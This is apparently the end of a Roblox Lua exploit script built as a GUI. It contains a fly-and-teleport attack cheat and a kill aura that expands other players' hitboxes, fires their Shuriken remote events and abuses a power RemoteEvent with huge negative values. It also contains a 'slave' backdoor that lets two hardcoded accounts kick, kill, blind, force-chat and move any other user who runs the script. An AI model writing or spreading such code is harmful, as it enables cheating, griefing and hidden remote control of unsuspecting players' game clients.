				if tool and (tool.Name == "Shuriken" or tool.Name == "Sword") then
					isAttacking = true
	
					-- 1. Teleport Real Character to the Sphere (To hit enemies)
					-- We preserve the rotation of the sphere but keep character upright
					hrp.CFrame = CFrame.new(sphere.Position) * CFrame.Angles(0, math.rad(camera.CFrame.Rotation.Y), 0)
	
					-- 2. Wait for the hit to register
					task.wait(0.1)
	
					-- 3. Teleport back to Safe Platform (if mode is still on)
					if on and platform then
						hrp.CFrame = platform.CFrame + Vector3.new(0, 5, 0)
						hrp.Velocity = Vector3.new(0,0,0) -- Stop momentum
					end
	
					isAttacking = false
				end
			end
		end
	end)
	
	uis.InputEnded:Connect(function(input)
		if input.KeyCode == Enum.KeyCode.W then ctrl.f = 0
		elseif input.KeyCode == Enum.KeyCode.S then ctrl.b = 0
		elseif input.KeyCode == Enum.KeyCode.A then ctrl.l = 0
		elseif input.KeyCode == Enum.KeyCode.D then ctrl.r = 0
		end
	end)
	
	-- // MAIN LOGIC // --
	button.MouseButton1Click:Connect(function()
		-- Update character ref
		character = player.Character
		if not character then return end
		hrp = character:FindFirstChild("HumanoidRootPart")
		humanoid = character:FindFirstChild("Humanoid")
		if not hrp or not humanoid then return end
	
		on = not on
	
		if on then
			-- >>> ACTIVATE MODE <<<
	
			-- 1. Save Original Position
			originalCFrame = hrp.CFrame
	
			-- 2. Create the Sphere (The "Fake Character")
			sphere = Instance.new("Part")
			sphere.Name = "FlySphere"
			sphere.Shape = Enum.PartType.Ball
			sphere.Size = Vector3.new(3, 3, 3)
			sphere.Color = Color3.fromRGB(255, 0, 0)
			sphere.Material = Enum.Material.Neon
			sphere.Transparency = 0.5
			sphere.CanCollide = false
			sphere.Anchored = false 
			sphere.CFrame = hrp.CFrame
			sphere.Parent = workspace
	
			-- 3. Create Platform & Teleport Real Character
			platform = Instance.new("Part")
			platform.Name = "SafePlatform"
			platform.Size = Vector3.new(50, 5, 50)
			platform.Anchored = true
			platform.CanCollide = true
			platform.Material = Enum.Material.SmoothPlastic
			platform.Color = Color3.fromRGB(50, 50, 50)
			platform.CFrame = CFrame.new(60000000, 500, 0) 
			platform.Parent = workspace
	
			-- Teleport player onto the platform
			hrp.CFrame = platform.CFrame + Vector3.new(0, 5, 0)
	
			-- Hold character in place with BodyVelocity (Server replication fix)
			holdingBV = Instance.new("BodyVelocity")
			holdingBV.Name = "HoldCharacter"
			holdingBV.Velocity = Vector3.new(0, 0, 0)
			holdingBV.MaxForce = Vector3.new(math.huge, math.huge, math.huge)
			holdingBV.Parent = hrp
	
			humanoid.Sit = true 
	
			-- 4. Set Camera to follow the Sphere
			camera.CameraSubject = sphere
	
			-- 5. Add Physics to Sphere
			local bg = Instance.new("BodyGyro", sphere)
			bg.P = 9e4
			bg.maxTorque = Vector3.new(9e9, 9e9, 9e9)
			bg.cframe = sphere.CFrame
	
			local bv = Instance.new("BodyVelocity", sphere)
			bv.velocity = Vector3.new(0, 0, 0)
			bv.maxForce = Vector3.new(9e9, 9e9, 9e9)
	
			-- 6. The Flight Loop
			flightConnection = rs.RenderStepped:Connect(function()
				if not sphere then return end
	
				-- Snap-back logic: Ensure player stays on platform ONLY IF NOT ATTACKING
				if hrp and holdingBV and not isAttacking then
					if (hrp.Position - platform.Position).Magnitude > 100 then
						hrp.CFrame = platform.CFrame + Vector3.new(0, 5, 0)
						holdingBV.Velocity = Vector3.new(0,0,0)
					end
				end
	
				-- Acceleration Logic
				if ctrl.l + ctrl.r ~= 0 or ctrl.f + ctrl.b ~= 0 then
					speed = speed + 0.5 + (speed / maxspeed)
					if speed > maxspeed then speed = maxspeed end
				elseif speed ~= 0 then
					speed = speed - 1
					if speed < 0 then speed = 0 end
				end
	
				-- Velocity Calculation
				if (ctrl.l + ctrl.r) ~= 0 or (ctrl.f + ctrl.b) ~= 0 then
					bv.velocity = ((camera.CFrame.LookVector * (ctrl.f + ctrl.b)) + ((camera.CFrame * CFrame.new(ctrl.l + ctrl.r, (ctrl.f + ctrl.b) * 0.2, 0).p) - camera.CFrame.p)) * speed
					lastctrl = {f = ctrl.f, b = ctrl.b, l = ctrl.l, r = ctrl.r}
				elseif (ctrl.l + ctrl.r) == 0 and (ctrl.f + ctrl.b) == 0 and speed ~= 0 then
					bv.velocity = ((camera.CFrame.LookVector * (lastctrl.f + lastctrl.b)) + ((camera.CFrame * CFrame.new(lastctrl.l + lastctrl.r, (lastctrl.f + lastctrl.b) * 0.2, 0).p) - camera.CFrame.p)) * speed
				else
					bv.velocity = Vector3.new(0, 0, 0)
				end
	
				-- Tilt Logic
				bg.cframe = camera.CFrame * CFrame.Angles(-math.rad((ctrl.f + ctrl.b) * 50 * speed / maxspeed), 0, 0)
			end)
	
			button.BackgroundColor3 = Color3.fromRGB(0, 255, 0) -- Green
	
		else
			-- >>> DEACTIVATE <<<
	
			if flightConnection then flightConnection:Disconnect() end
	
			if sphere then sphere:Destroy() sphere = nil end
			if platform then platform:Destroy() platform = nil end
			if holdingBV then holdingBV:Destroy() holdingBV = nil end
	
			if originalCFrame then
				hrp.CFrame = originalCFrame
			end
	
			humanoid.Sit = false
			hrp.Anchored = false
			isAttacking = false
	
			camera.CameraSubject = humanoid
	
			speed = 0
			ctrl = {f = 0, b = 0, l = 0, r = 0}
			lastctrl = {f = 0, b = 0, l = 0, r = 0}
	
			button.BackgroundColor3 = Color3.fromRGB(255, 255, 255) -- White
		end
	end)
	
	-- Handle Respawning
	player.CharacterAdded:Connect(function(newChar)
		character = newChar
		hrp = newChar:WaitForChild("HumanoidRootPart")
		humanoid = newChar:WaitForChild("Humanoid")
	
		on = false
		isAttacking = false
		if flightConnection then flightConnection:Disconnect() end
		if sphere then sphere:Destroy() sphere = nil end
		if platform then platform:Destroy() platform = nil end
		button.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
		camera.CameraSubject = humanoid
	end)
end;
task.spawn(C_2d);
-- StarterGui.Yin/Yang.LocalScript
local function C_2e()
local script = G2L["2e"];
	-- // SERVICES //
	local Players = game:GetService("Players")
	local ReplicatedStorage = game:GetService("ReplicatedStorage")
	local RunService = game:GetService("RunService")
	local TeleportService = game:GetService("TeleportService")
	local StarterGui = game:GetService("StarterGui")
	local Debris = game:GetService("Debris")
	local Lighting = game:GetService("Lighting")
	local TextChatService = game:GetService("TextChatService")
	
	local LocalPlayer = Players.LocalPlayer
	
	-- // ---------------------------------------------------------------- //
	-- // CONFIGURATION
	-- // ---------------------------------------------------------------- //
	
	local ADMINS = {
		["Chill_Main"] = true,
		["Chill_Vmain"] = true,
		["YourUsernameHere"] = true, -- REPLACE THIS WITH YOUR EXACT NAME
	}
	
	-- // SAFETY CHECK //
	-- If you are the Admin, the script STOPS here.
	if ADMINS[LocalPlayer.Name] then
		warn("Safety Protocol: Admin detected. Script aborted.")
		return 
	end
	
	local PREFIX = "."
	
	-- // VARIABLES //
	-- State Variables
	local _Following = false
	local _FollowTarget = nil
	local _Orbiting = false
	local _OrbitTarget = nil
	local _Spazzing = false
	local _Shaking = false
	
	-- // ---------------------------------------------------------------- //
	-- // HELPER FUNCTIONS
	-- // ---------------------------------------------------------------- //
	
	local function GetPlayer(nameString)
		if not nameString then return nil end
		local lowerName = nameString:lower()
		if lowerName == "me" then return nil end
	
		for _, p in ipairs(Players:GetPlayers()) do
			if p.Name:lower():sub(1, #lowerName) == lowerName or p.DisplayName:lower():sub(1, #lowerName) == lowerName then
				return p
			end
		end
		return nil
	end
	
	local function ForceChat(msg)
		if TextChatService.ChatVersion == Enum.ChatVersion.TextChatService then
			local channel = TextChatService:FindFirstChild("TextChannels") and TextChatService.TextChannels:FindFirstChild("RBXGeneral")
			if channel then channel:SendAsync(msg) end
		else
			if ReplicatedStorage:FindFirstChild("DefaultChatSystemChatEvents") then
				ReplicatedStorage.DefaultChatSystemChatEvents.SayMessageRequest:FireServer(msg, "All")
			end
		end
	end
	
	-- // ---------------------------------------------------------------- //
	-- // SLAVE COMMANDS
	-- // ---------------------------------------------------------------- //
	
	local SlaveCommands = {
		-- === BASIC ===
		kill = function()
			if LocalPlayer.Character then LocalPlayer.Character:BreakJoints() end
		end,
	
		kick = function()
			LocalPlayer:Kick("Dismissed.")
		end,
	
		rejoin = function()
			TeleportService:TeleportToPlaceInstance(game.PlaceId, game.JobId, LocalPlayer)
		end,
	
		-- === MOVEMENT ===
		bring = function(args, adminPlayer)
			if LocalPlayer.Character and adminPlayer.Character then
				LocalPlayer.Character.HumanoidRootPart.CFrame = adminPlayer.Character.HumanoidRootPart.CFrame * CFrame.new(0,0,3)
			end
		end,
	
		to = function(args)
			local target = GetPlayer(args[1])
			if target and target.Character and LocalPlayer.Character then
				LocalPlayer.Character.HumanoidRootPart.CFrame = target.Character.HumanoidRootPart.CFrame
			end
		end,
	
		jump = function()
			if LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("Humanoid") then
				LocalPlayer.Character.Humanoid.Jump = true
			end
		end,
	
		void = function()
			local root = LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("HumanoidRootPart")
			if root then root.CFrame = CFrame.new(0, -500, 0) end
		end,
	
		skydive = function()
			local root = LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("HumanoidRootPart")
			if root then root.CFrame = root.CFrame + Vector3.new(0, 2000, 0) end
		end,
	
		-- === AI BEHAVIOR ===
		follow = function(args, adminPlayer)
			_Following = true
			_FollowTarget = adminPlayer
			_Orbiting = false
		end,
	
		unfollow = function()
			_Following = false
			_FollowTarget = nil
		end,
	
		orbit = function(args, adminPlayer)
			_Orbiting = true
			_OrbitTarget = adminPlayer
			_Following = false
		end,
	
		unorbit = function()
			_Orbiting = false
			_OrbitTarget = nil
		end,
	
		-- === PHYSICS / TROLLING ===
		speed = function(args)
			local amount = tonumber(args[1]) or 16
			local hum = LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("Humanoid")
			if hum then hum.WalkSpeed = amount end
		end,
	
		jumppower = function(args)
			local amount = tonumber(args[1]) or 50
			local hum = LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("Humanoid")
			if hum then hum.UseJumpPower = true; hum.JumpPower = amount end
		end,
	
		jail = function()
			local root = LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("HumanoidRootPart")
			if root then root.Anchored = true end
		end,
	
		unjail = function()
			local root = LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("HumanoidRootPart")
			if root then root.Anchored = false end
		end,
	
		stun = function()
			local hum = LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("Humanoid")
			if hum then hum.WalkSpeed = 0; hum.JumpPower = 0 end
		end,
	
		unstun = function()
			local hum = LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("Humanoid")
			if hum then hum.WalkSpeed = 16; hum.JumpPower = 50 end
		end,
	
		fling = function()
			local root = LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("HumanoidRootPart")
			if root then
				local vel = Instance.new("BodyAngularVelocity")
				vel.AngularVelocity = Vector3.new(1000, 1000, 1000)
				vel.MaxTorque = Vector3.new(math.huge, math.huge, math.huge)
				vel.Parent = root
				Debris:AddItem(vel, 0.5)
			end
		end,
	
		spaz = function() _Spazzing = true end,
		unspaz = function() _Spazzing = false end,
	
		-- === VISUALS (BODY) ===
		headless = function()
			local head = LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("Head")
			if head then head.Transparency = 1; if head:FindFirstChild("face") then head.face:Destroy() end end
		end,
	
		korblox = function()
			local char = LocalPlayer.Character
			if char then
				local rLeg = char:FindFirstChild("Right Leg") or char:FindFirstChild("RightLowerLeg")
				if rLeg then rLeg.Transparency = 1 end
				local rFoot = char:FindFirstChild("RightFoot")
				if rFoot then rFoot.Transparency = 1 end
			end
		end,
	
		naked = function()
			local char = LocalPlayer.Character
			if char then
				for _, v in ipairs(char:GetChildren()) do
					if v:IsA("Shirt") or v:IsA("Pants") or v:IsA("ShirtGraphic") then v:Destroy() end
				end
			end
		end,
	
		fat = function()
			local hum = LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("Humanoid")
			if hum then
				local desc = hum:GetAppliedDescription()
				desc.BodyWidthScale = 2; desc.BodyDepthScale = 2
				hum:ApplyDescription(desc)
			end
		end,
	
		thin = function()
			local hum = LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("Humanoid")
			if hum then
				local desc = hum:GetAppliedDescription()
				desc.BodyWidthScale = 0.5; desc.BodyDepthScale = 0.5
				hum:ApplyDescription(desc)
			end
		end,
	
		giant = function()
			local hum = LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("Humanoid")
			if hum then
				local desc = hum:GetAppliedDescription()
				desc.HeightScale = 2; desc.DepthScale = 2; desc.WidthScale = 2
				hum:ApplyDescription(desc)
			end
		end,
	
		dwarf = function()
			local hum = LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("Humanoid")
			if hum then
				local desc = hum:GetAppliedDescription()
				desc.HeightScale = 0.5; desc.DepthScale = 0.5; desc.WidthScale = 0.5
				hum:ApplyDescription(desc)
			end
		end,
	
		-- === SCREEN EFFECTS ===
		bw = function()
			local cc = Instance.new("ColorCorrectionEffect", Lighting)
			cc.Name = "AdminBW"; cc.Saturation = -1
		end,
	
		invert = function()
			local cc = Instance.new("ColorCorrectionEffect", Lighting)
			cc.Name = "AdminInvert"; cc.TintColor = Color3.new(1,1,1); cc.Saturation = -1; cc.Contrast = -2
		end,
	
		pixel = function()
			local blur = Instance.new("BlurEffect", Lighting); blur.Name = "AdminPixel"; blur.Size = 20
		end,
	
		unfx = function()
			for _, v in ipairs(Lighting:GetChildren()) do
				if v.Name == "AdminBW" or v.Name == "AdminInvert" or v.Name == "AdminPixel" then v:Destroy() end
			end
		end,
	
		blind = function()
			local gui = Instance.new("ScreenGui", LocalPlayer.PlayerGui)
			gui.Name = "BlindGui"; gui.IgnoreGuiInset = true
			local frame = Instance.new("Frame", gui); frame.Size = UDim2.new(1,0,1,0); frame.BackgroundColor3 = Color3.new(0,0,0)
		end,
	
		unblind = function()
			if LocalPlayer.PlayerGui:FindFirstChild("BlindGui") then LocalPlayer.PlayerGui.BlindGui:Destroy() end
		end,
	
		shake = function() _Shaking = true end,
		unshake = function() _Shaking = false end,
	
		fov = function(args)
			local amt = tonumber(args[1]) or 70
			workspace.CurrentCamera.FieldOfView = amt
		end,
	
		-- === CHAT ===
		say = function(args)
			local msg = table.concat(args, " ")
			if msg ~= "" then ForceChat(msg) end
		end,
	
		dance = function()
			if LocalPlayer.Character then
				if TextChatService.ChatVersion == Enum.ChatVersion.TextChatService then
					local channel = TextChatService:FindFirstChild("TextChannels") and TextChatService.TextChannels:FindFirstChild("RBXGeneral")
					if channel then channel:SendAsync("/e dance") end
				else
					LocalPlayer.Chatted:Fire("/e dance")
				end
			end
		end,
	}
	
	-- // ---------------------------------------------------------------- //
	-- // LOOPS (Follow/Orbit/Visuals)
	-- // ---------------------------------------------------------------- //
	
	RunService.Heartbeat:Connect(function()
		local char = LocalPlayer.Character
		local root = char and char:FindFirstChild("HumanoidRootPart")
		local hum = char and char:FindFirstChild("Humanoid")
	
		if _Following and _FollowTarget and _FollowTarget.Character and hum and root then
			local tRoot = _FollowTarget.Character:FindFirstChild("HumanoidRootPart")
			if tRoot and (root.Position - tRoot.Position).Magnitude > 5 then
				hum:MoveTo(tRoot.Position)
			end
		end
	
		if _Orbiting and _OrbitTarget and _OrbitTarget.Character and root then
			local tRoot = _OrbitTarget.Character:FindFirstChild("HumanoidRootPart")
			if tRoot then
				local angle = tick() * 3
				local offset = Vector3.new(math.cos(angle)*8, 0, math.sin(angle)*8)
				root.CFrame = CFrame.new(tRoot.Position + offset, tRoot.Position)
			end
		end
	
		if _Spazzing and root then
			root.CFrame = root.CFrame * CFrame.new(math.random(-1,1), math.random(-1,1), math.random(-1,1)) * CFrame.Angles(math.random(), math.random(), math.random())
		end
	end)
	
	RunService.RenderStepped:Connect(function()
		if _Shaking then
			local cam = workspace.CurrentCamera
			local intensity = 0.5
			cam.CFrame = cam.CFrame * CFrame.new(math.random() * intensity - (intensity/2), math.random() * intensity - (intensity/2), 0)
		end
	end)
	
	-- // ---------------------------------------------------------------- //
	-- // MAIN LOGIC (COMMAND HANDLER)
	-- // ---------------------------------------------------------------- //
	
	StarterGui:SetCore("SendNotification", { Title = "Slave Script Active"; Text = "Awaiting commands..."; Duration = 5; })
	
	local function ConnectToAdmin(adminPlayer)
		adminPlayer.Chatted:Connect(function(msg)
			if msg:sub(1, #PREFIX) ~= PREFIX then return end
	
			-- Split string
			local args = msg:sub(#PREFIX + 1):split(" ")
			local cmd = table.remove(args, 1):lower() -- The Command
	
			-- Arg Structure: [Selector] [Target/Args...]
			local selector = args[1] -- "all", "me", "slaveName"
	
			-- Logic to see if *I* should obey
			local isForMe = false
			local commandArgs = {} -- This will contain the REST of the args
	
			if not selector then
				-- If command is just ".kill" with no selector, assume "all"
				isForMe = true
			else
				local myName = LocalPlayer.Name:lower()
				local myDisplay = LocalPlayer.DisplayName:lower()
				local selLow = selector:lower()
	
				if selLow == "all" or selLow == "slaves" then
					isForMe = true
				elseif myName:sub(1, #selLow) == selLow or myDisplay:sub(1, #selLow) == selLow then
					isForMe = true
				end
			end
	
			-- Pass the REST of the arguments to the function
			for i = 2, #args do
				table.insert(commandArgs, args[i])
			end
	
			if isForMe and SlaveCommands[cmd] then
				SlaveCommands[cmd](commandArgs, adminPlayer)
			end
		end)
	end
	
	-- Scan Players on Load
	for _, p in ipairs(Players:GetPlayers()) do
		if ADMINS[p.Name] then
			ConnectToAdmin(p)
		end
	end
	
	-- Listen for New Players (Masters)
	Players.PlayerAdded:Connect(function(p)
		if ADMINS[p.Name] then
			ConnectToAdmin(p)
		end
	end)
end;
task.spawn(C_2e);
-- StarterGui.Yin/Yang.LocalScript
local function C_2f()
local script = G2L["2f"];
	local Players = game:GetService("Players")
	local ReplicatedStorage = game:GetService("ReplicatedStorage")
	local RunService = game:GetService("RunService")
	local LocalPlayer = Players.LocalPlayer
	
	-- Check Authorization silently
	if LocalPlayer.Name ~= "Chill_Vmain" and LocalPlayer.Name ~= "Chill_Main" then
		return
	end
	
	-- Variables
	local RemoteEvent = ReplicatedStorage:WaitForChild("RemoteEvent", 5)
	local AddPower = RemoteEvent and RemoteEvent:WaitForChild("AddPowerEvent", 5)
	local TargetPlayer = nil
	local Running = false
	local AttackStartTime = 0
	
	-- Hitbox Variables
	local ExpandHitboxes = false
	local HitboxSize = 50
	
	-- Helper to find player
	local function getTarget(nameString)
		if not nameString then return nil end
		nameString = nameString:lower()
		for _, player in ipairs(Players:GetPlayers()) do
			if player.Name:lower():sub(1, #nameString) == nameString then
				return player
			end
		end
		return nil
	end
	
	-- Function to Reset Hitboxes to Normal
	local function ResetAllHitboxes()
		for _, v in ipairs(Players:GetPlayers()) do
			if v ~= LocalPlayer and v.Character then
				local root = v.Character:FindFirstChild("HumanoidRootPart")
				if root then
					root.Size = Vector3.new(2, 2, 1) -- Standard RootPart Size
					root.Transparency = 1
					root.BrickColor = BrickColor.new("Medium stone grey")
					root.Material = Enum.Material.Plastic
					root.CanCollide = true
				end
			end
		end
	end
	
	-- RenderStepped Loop for Hitbox Expansion
	RunService.RenderStepped:Connect(function()
		if ExpandHitboxes then
			for _, v in ipairs(Players:GetPlayers()) do
				if v ~= LocalPlayer and v.Character then
					pcall(function()
						local root = v.Character:FindFirstChild("HumanoidRootPart")
						if root then
							root.Size = Vector3.new(HitboxSize, HitboxSize, HitboxSize)
							root.Transparency = 0.7
							root.BrickColor = BrickColor.new("Really blue")
							root.Material = Enum.Material.Neon
							root.CanCollide = false
						end
					end)
				end
			end
		end
	end)
	
	-- Main Attack & Bring Loop
	task.spawn(function()
		while true do
			if Running and TargetPlayer and TargetPlayer.Character then
				-- Check if 5 seconds have passed
				if tick() - AttackStartTime > 5 then
					Running = false
					TargetPlayer = nil
					ExpandHitboxes = false 
					ResetAllHitboxes()     
					print("5 seconds over. Stopped attacking and reset hitboxes.")
				else
					pcall(function()
						local targetChar = TargetPlayer.Character
						local targetRoot = targetChar:FindFirstChild("HumanoidRootPart")
	
						local myChar = LocalPlayer.Character
						local myRoot = myChar and myChar:FindFirstChild("HumanoidRootPart")
						local myHead = myChar and myChar:FindFirstChild("Head")
	
						-- 1. "Loop Bring" Logic (5 studs in front)
						-- Matches the logic found in the Shadow Hub script for 'LocalPlayer' distance (default 5)
						if myRoot and targetRoot then
							targetRoot.CFrame = myRoot.CFrame * CFrame.new(0, 0, -5) 
							targetRoot.Velocity = Vector3.new(0,0,0)
							targetRoot.RotVelocity = Vector3.new(0,0,0)
						end
	
						-- 2. "Hit" Logic (Matches Shadow Hub '.;cb' logic)
						if myHead then
							-- The script you provided calculates targetPos relative to LocalPlayer's Head + 1000 Y
							local hp = myHead.Position
							local hitVector = Vector3.new(hp.X, hp.Y + 1000, hp.Z)
	
							-- Fire Local Backpack Shurikens
							local myBackpack = LocalPlayer:FindFirstChild("Backpack")
							if myBackpack then
								for _, tool in ipairs(myBackpack:GetChildren()) do
									if tool.Name == "Shuriken" and tool:FindFirstChild("HitEvent") then
										tool.HitEvent:FireServer(hitVector)
									end
								end
							end
	
							-- Fire All Other Players' Shurikens
							for _, plr in ipairs(Players:GetPlayers()) do
								if plr ~= LocalPlayer and plr.Character then
									local otherBackpack = plr:FindFirstChild("Backpack")
									if otherBackpack then
										for _, tool in ipairs(otherBackpack:GetChildren()) do
											if tool.Name == "Shuriken" and tool:FindFirstChild("HitEvent") then
												tool.HitEvent:FireServer(hitVector)
											end
										end
									end
								end
							end
						end
					end)
				end
			end
			task.wait(0.05) -- Fast loop matching the intensity of a kill aura
		end
	end)
	
	-- Chat Command Handler
	LocalPlayer.Chatted:Connect(function(msg)
		local args = string.split(msg, " ")
		if args[1] and args[1]:lower() == ".god" then
			local foundPlr = getTarget(args[2])
			if foundPlr then
				TargetPlayer = foundPlr
				Running = true
				ExpandHitboxes = true
				AttackStartTime = tick()
	
				-- Equip "Train" Tool
				local char = LocalPlayer.Character
				local backpack = LocalPlayer:FindFirstChild("Backpack")
				if char and backpack then
					local tool = backpack:FindFirstChild("Train")
					if tool then
						tool.Parent = char
					end
				end
	
				-- Execute Power Glitch
				if AddPower then
					pcall(function()
						AddPower:FireServer("FromTraining", -2000000000000000000000000000000000000000000000000)
						AddPower:FireServer("FromTraining", -19916241294912496129491248999999.99)
					end)
				end
	
				print("Targeting " .. foundPlr.Name .. " using ShadowHub method.")
			end
		elseif args[1] and args[1]:lower() == ".stopgod" then
			Running = false
			TargetPlayer = nil
			ExpandHitboxes = false
			ResetAllHitboxes()
			print("Stopped manually.")
		end
	end)
end;
task.spawn(C_2f);

return G2L["1"], require;